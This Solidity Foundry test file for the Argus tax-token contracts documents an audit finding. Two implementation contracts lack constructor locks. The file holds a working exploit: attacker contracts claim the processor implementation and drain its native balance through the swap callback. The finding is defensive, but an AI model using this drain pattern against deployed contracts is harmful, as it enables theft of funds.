// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";

import {ArgusDividendTracker} from "../../src/ArgusDividendTracker.sol";
import {ArgusFeeLocker} from "../../src/ArgusFeeLocker.sol";
import {ArgusTaxProcessor} from "../../src/ArgusTaxProcessor.sol";
import {ArgusTaxToken, InitParams} from "../../src/ArgusTaxToken.sol";
import {INonfungiblePositionManager} from "../../src/interfaces/IUniswapV3.sol";
import {ArgusUnits} from "../../src/libraries/ArgusUnits.sol";
import {ArgusErrors, TaxConfig} from "../../src/types/ArgusTypes.sol";

interface IVmDeal {
    function deal(address who, uint256 newBalance) external;
}

/// @notice Arc's `0x3600` view, modelled the same way {ArgusTaxProcessor.t.sol}
///         models it: `balanceOf` is a 6dp view of the native balance and
///         `transfer` MOVES that native balance.
contract MockArcUsdc {
    IVmDeal internal constant VM = IVmDeal(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 internal constant SCALE = 1e12;

    function balanceOf(address account) external view returns (uint256) {
        return account.balance / SCALE;
    }

    function transfer(address to, uint256 amountUsdc6) external returns (bool) {
        uint256 amountNative18 = amountUsdc6 * SCALE;
        require(msg.sender.balance >= amountNative18, "USDC: insufficient");
        VM.deal(msg.sender, msg.sender.balance - amountNative18);
        VM.deal(to, to.balance + amountNative18);
        return true;
    }
}

/// @dev The only thing {ArgusTaxProcessor-uniswapV3SwapCallback} asks of `token`.
contract AttackerToken {
    address public mainPool;

    function setMainPool(address p) external {
        mainPool = p;
    }
}

/// @dev The only thing that callback asks of the pool, plus the ability to BE
///      `msg.sender` when it fires.
contract AttackerPool {
    address public token0 = ArgusUnits.USDC;
    address public token1 = address(0xdead);

    function drain(address victim, int256 owedUsdc6, address payable to) external {
        ArgusTaxProcessor(payable(victim)).uniswapV3SwapCallback(owedUsdc6, int256(0), "");
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "forward failed");
    }

    receive() external payable {}
}

/// @notice Two of the four clone targets lock their implementation in a
///         constructor and two do not.
///
/// @dev {ArgusTaxToken-constructor} (`src/ArgusTaxToken.sol:157`) and
///      {ArgusFeeLocker-constructor} (`src/ArgusFeeLocker.sol:181`) each set
///      `_initialized = true` and each carry a comment saying why. Neither
///      {ArgusTaxProcessor} nor {ArgusDividendTracker} has a constructor at all, so
///      their implementations ship initializable by anyone.
///
///      Clones never read implementation storage, so a launch is unaffected.
///      What is affected is native that ever lands on the processor
///      implementation address, which is provably takeable once a stranger owns
///      the `token` pointer.
contract ImplementationLockTest is Test {
    address internal constant ATTACKER = address(0xA11CE);
    address internal constant TREASURY = address(0x7);
    address internal constant CREATOR = address(0x8);

    ArgusTaxToken internal tokenImpl;
    ArgusFeeLocker internal lockerImpl;
    ArgusTaxProcessor internal processorImpl;
    ArgusDividendTracker internal trackerImpl;

    function setUp() public {
        vm.etch(ArgusUnits.USDC, address(new MockArcUsdc()).code);

        tokenImpl = new ArgusTaxToken();
        lockerImpl = new ArgusFeeLocker();
        processorImpl = new ArgusTaxProcessor();
        trackerImpl = new ArgusDividendTracker();
    }

    function _cfg() internal pure returns (TaxConfig memory cfg) {
        cfg = TaxConfig({
            buyTaxBps: 500,
            sellTaxBps: 500,
            creatorBps: 5_000,
            burnBps: 3_000,
            dividendBps: 2_000,
            creatorWallet: CREATOR,
            taxDuration: 0,
            minimumShareBalance: 0
        });
    }

    // ------------------------------------------------------------- the gap --

    /// @notice The two that DO lock refuse a stranger's `initialize`.
    function test_tokenAndLockerImplementationsAreLocked() public {
        InitParams memory p = InitParams({
            name: "Stolen",
            symbol: "STLN",
            logoURI: "",
            totalSupply: 1e27,
            supplyRecipient: ATTACKER,
            owner: ATTACKER,
            portal: ATTACKER,
            taxProcessor: address(processorImpl),
            dividendTracker: address(trackerImpl),
            extraExempt: new address[](0),
            config: _cfg()
        });

        vm.prank(ATTACKER);
        vm.expectRevert(ArgusErrors.AlreadyInitialized.selector);
        tokenImpl.initialize(p);

        vm.prank(ATTACKER);
        vm.expectRevert(ArgusErrors.AlreadyInitialized.selector);
        lockerImpl.initialize(INonfungiblePositionManager(address(0x1234)), TREASURY, CREATOR, 5_000);
    }

    /// @notice The two that do NOT lock accept it, from a stranger, forever.
    function test_processorAndTrackerImplementationsAreClaimableByAnyone() public {
        AttackerToken fakeToken = new AttackerToken();

        vm.prank(ATTACKER);
        processorImpl.initialize(address(fakeToken), address(0xBEEF), ATTACKER, 0, _cfg());
        assertEq(processorImpl.token(), address(fakeToken), "processor impl claimed");
        assertEq(processorImpl.treasury(), ATTACKER, "attacker is the impl treasury");

        vm.prank(ATTACKER);
        trackerImpl.initialize(address(fakeToken), ATTACKER, 0);
        assertEq(trackerImpl.token(), address(fakeToken), "tracker impl claimed");

        // And, being a real `initialize`, it is one-shot: nobody can take it back.
        vm.expectRevert(ArgusErrors.AlreadyInitialized.selector);
        processorImpl.initialize(address(fakeToken), address(0xBEEF), TREASURY, 0, _cfg());
    }

    // ------------------------------------------------------------ the drain --

    /// @notice Native sitting on the processor IMPLEMENTATION is takeable in
    ///         full by whoever claims it.
    ///
    /// @dev The chain: `uniswapV3SwapCallback` authorises on
    ///      `IArgusTaxToken(token).mainPool()` (`src/ArgusTaxProcessor.sol:467`), and
    ///      on an unclaimed implementation `token` is whatever the attacker
    ///      wrote. It then pays `msg.sender` an amount the attacker also chose
    ///      (`:483`), out of a native balance that on Arc IS the USDC balance.
    function test_unlockedProcessorImplementationLeaksStrayNative() public {
        uint256 stray = 5_000e18; // $5,000 of Arc native, i.e. 5_000e6 in the 6dp view
        vm.deal(address(processorImpl), stray);

        AttackerToken fakeToken = new AttackerToken();
        AttackerPool fakePool = new AttackerPool();
        fakeToken.setMainPool(address(fakePool));

        // 1. claim the implementation, pointing `token` at a contract we own
        vm.prank(ATTACKER);
        processorImpl.initialize(address(fakeToken), address(0xBEEF), ATTACKER, 0, _cfg());

        assertEq(ATTACKER.balance, 0, "attacker starts empty");

        // 2. call the swap callback from the address our own `token` names as
        //    the pool, asking for the whole balance in 6dp units
        vm.prank(ATTACKER);
        fakePool.drain(address(processorImpl), int256(stray / 1e12), payable(ATTACKER));

        assertEq(address(processorImpl).balance, 0, "implementation drained");
        assertEq(ATTACKER.balance, stray, "attacker holds it");
    }

    /// @notice The same gap on the tracker has no fund path, and saying so is
    ///         part of the finding.
    ///
    /// @dev A claimed tracker implementation lets the attacker mint shares and
    ///      deposit, but `_deposit` only ever advances the accumulator by value
    ///      the caller actually sent, so a payout is bounded by that deposit and
    ///      stray balance survives untouched.
    function test_unlockedTrackerImplementationCannotReachStrayNative() public {
        uint256 stray = 1_000e18;
        vm.deal(address(trackerImpl), stray);

        AttackerToken fakeToken = new AttackerToken();

        // Not ATTACKER as the processor: `initialize` permanently excludes that
        // address from earning, which would make this test pass for the wrong
        // reason.
        vm.prank(ATTACKER);
        trackerImpl.initialize(address(fakeToken), address(0xBEEF), 0);

        // The attacker's own contract is `token`, so it may move shares.
        vm.prank(address(fakeToken));
        trackerImpl.setShare(ATTACKER, 1e18);

        vm.deal(ATTACKER, 1e18);
        vm.prank(ATTACKER);
        trackerImpl.deposit{value: 1e18}();

        vm.prank(ATTACKER);
        trackerImpl.claim(ATTACKER);

        // Got their own deposit back and not one wei of the stray balance.
        assertEq(ATTACKER.balance, 1e18, "only their own deposit returned");
        assertEq(address(trackerImpl).balance, stray, "stray balance untouched");
    }
}
